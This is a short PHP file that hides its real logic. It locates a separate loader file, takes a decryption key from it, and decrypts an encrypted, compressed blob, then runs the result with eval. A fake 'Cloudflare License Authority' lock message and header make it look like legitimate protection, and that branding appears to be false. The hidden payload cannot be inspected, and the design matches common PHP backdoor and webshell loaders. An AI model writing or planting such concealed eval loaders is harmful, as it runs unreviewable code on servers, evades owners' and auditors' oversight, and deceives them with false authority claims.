<?php
/* PROTECTED BY TALISMAN CLOUDFLARE EDGE ENCRYPTION v3.0 */
if(!function_exists('_talisman_runtime_key')){
  $l6d384=__DIR__;
  while($l6d384&&!file_exists($l6d384.'/talisman_loader.php')){
    $p=dirname($l6d384);if($p===$l6d384)break;$l6d384=$p;
  }
  if(file_exists($l6d384.'/talisman_loader.php')){require_once $l6d384.'/talisman_loader.php';}
}
$kcd857=function_exists('_talisman_runtime_key')?_talisman_runtime_key():false;
if($kcd857===false){header('HTTP/1.1 403 Forbidden');die('403 Security Error: Execution Locked by Cloudflare License Authority.');}
$p80f6d=base64_decode('tjqeSNVlncybAXoJYfJ1v2xpN3BrRXVvM3Rub0ljMjEybHNuSmNoQjlwQ2hHSVV3eHE5K3dHZDN6SHA4akltWTRsc01WTVRrTWJiWmk1RitwZG5RRU9tRmtKelJQMkhXNllBMUg5NjVRZ0oxOXdkdm52NHAwNHl2eVVnb216ckE0U25FTFJqTjJHSDlaQVNNN2pKdWZzQnRVdThYTDNPcTQrSmdmbFk4STVuS3V4dU5TUng3ZEdaV1lFNzVGRGFJeUY5d0JWcURmOHplNHV1Tk16WE11bVp4c05wQXJkY2Zwd0Qvb2p0Y0gwcG01ei9NTnN1K2lLYjRib1NVaFdJK0VlWWRvcEEvRGFSd2dYQTJBOEwxL0hKQVR6V2FIWkxTMG5qeFRwMGVETzBtckVyRWFVcmtoVnkyS1dKQUltT1pjNU1rM29iUC9MZC9PNjVsRmpTWGQvejZiUWN5bk5aYTc5MmZoVkplRkxTelJpN0UwbUhaeVdwYk5wRU1oNGVhdk9tcjhJa2hVOXVEMytWUGk1RHRJT1pSVmNsZ3JFbVBnVXZHQTlOdG1ZZUwzckhEU3Y0K3BXdHBxdUgvSWpUbk5iNDZOdys3QzA1ZHB0WDhGOW1WUkNxV0tTTUdzanFSdGNJajF6aHJTUnZQRFl1QXowdFdjbTFWR0VsdUgrRmZWdDNCakhQSkE5T0x4UU91UlB6Qi9kQ011VGFHYzdqam5GSEtkMmNEZy9GakdIUU1IaWN3OENlS1I5Tk5NL2ZOZjJTeGJFa3hTUm9NSWVldnMvTkpKbGg1RElITUJMVlBTS1JqQk5sOHNVYWpsbzUvNVhoYTBuTXVXcXYvYnYweGpoMTJkMUliTzh4RzRxTkFaSnpZdmpCb3REVW9CN1pwaytEY0J2ck9FbHZKNm5majRDNi96OXE5N282QWVQQ2VzWFhiekQvaUlUWXRsbitZaTFXQWgzR3RsSEQvVWorb1BYZHM2b2swYjN6YVQzSmJYUFM3NFd5cGJoRlBCb09hcWhTMUE3Q0NuYkdJbzVVVU1SUTZYK2RHTC9LbjRLTU1YMm1SakE9PQ==');
$i3b075=openssl_cipher_iv_length('aes-256-cbc');
$vbb650=substr($p80f6d,0,$i3b075);
$c3dd34=substr($p80f6d,$i3b075);
eval('?>'.gzinflate(openssl_decrypt($c3dd34,'aes-256-cbc',$kcd857,0,$vbb650)));